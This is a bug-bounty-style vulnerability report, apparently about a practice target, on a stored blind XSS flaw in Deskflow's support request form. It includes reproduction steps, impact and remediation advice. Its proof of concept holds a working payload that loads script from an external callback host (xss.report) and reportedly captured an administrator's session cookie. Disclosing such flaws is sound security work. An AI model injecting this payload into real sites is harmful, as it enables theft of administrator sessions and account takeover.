## Title
Blind XSS - Deskflow Support Request

## Description
A Stored Blind Cross-Site Scripting (XSS) vulnerability was identified in Deskflow's support request functionality. The Name, Subject, and Description fields accept malicious input that is stored and later executed when an administrator views the submitted ticket. The reported execution is supported by callbacks received through XSS.Report.

**Affected URL:** https://deskflow.pwnedbox.site/request.php  
**Trigger URL:** https://deskflow.pwnedbox.site/admin/view.php?id=2

## Steps to Reproduce
1. Navigate to the Deskflow support request page.
2. Insert the supplied XSS payload into the Name, Subject, and Description fields.
3. Submit the support request.
4. Allow an administrator to access the submitted ticket through the administrative panel.
5. Monitor the XSS.Report dashboard for callbacks generated when the ticket is viewed.

## POC (Proof of Concept)

**Application:** Deskflow  
**Submission URL:** https://deskflow.pwnedbox.site/request.php  
**HTTP Method:** POST  
**Affected Fields:** Name, Subject, Description

**Payload:**
```html
'"><script src=https://xss.report/c/hakama6969></script>'"><script src=https://xss.report/c/hakama6969></script>
```

**Observed Result:**

The submitted support request retained the injected content. When the administrator opened the affected ticket at `https://deskflow.pwnedbox.site/admin/view.php?id=2`, the external JavaScript payload executed and generated callbacks on XSS.Report.

The supplied callback evidence identified the following details:

- **Execution Page:** `https://deskflow.pwnedbox.site/admin/view.php?id=2`
- **Referrer:** Administrator dashboard.
- **Origin:** `https://deskflow.pwnedbox.site`
- **Cookie:** The callback evidence indicated successful capture of the PHP session cookie. Its value is redacted in the report.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/5b64588f-825d-43c1-b8fd-d80cd44c387b" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/5a290b8b-941c-4496-afa9-24fc4731cc46" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/4ca902e6-ff3c-49fa-ba59-962a7e18f151" />

## Impact
An attacker can submit a support request containing malicious JavaScript that executes in the browser of an administrator who opens the ticket.

This may lead to:
- Execution of attacker-controlled scripts within the administrative interface.
- Exposure of sensitive information accessible to the administrator's browser.
- Disclosure of administrator session cookies, as indicated by the supplied callback evidence.
- Potential session hijacking or unauthorized administrative actions if the captured session remains valid and usable.

## Remediation
1. Apply context-specific output encoding to the Name, Subject, and Description fields before displaying them in the administrative interface.
2. Treat all submitted support request data as untrusted and prevent it from being interpreted as executable HTML or JavaScript.
3. Use a trusted allowlist-based HTML sanitizer if formatted HTML content is required.
4. Implement a restrictive Content Security Policy (CSP) to limit unauthorized script execution.
5. Set session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
6. Review administrator sessions potentially exposed through the vulnerability and invalidate affected sessions where necessary.
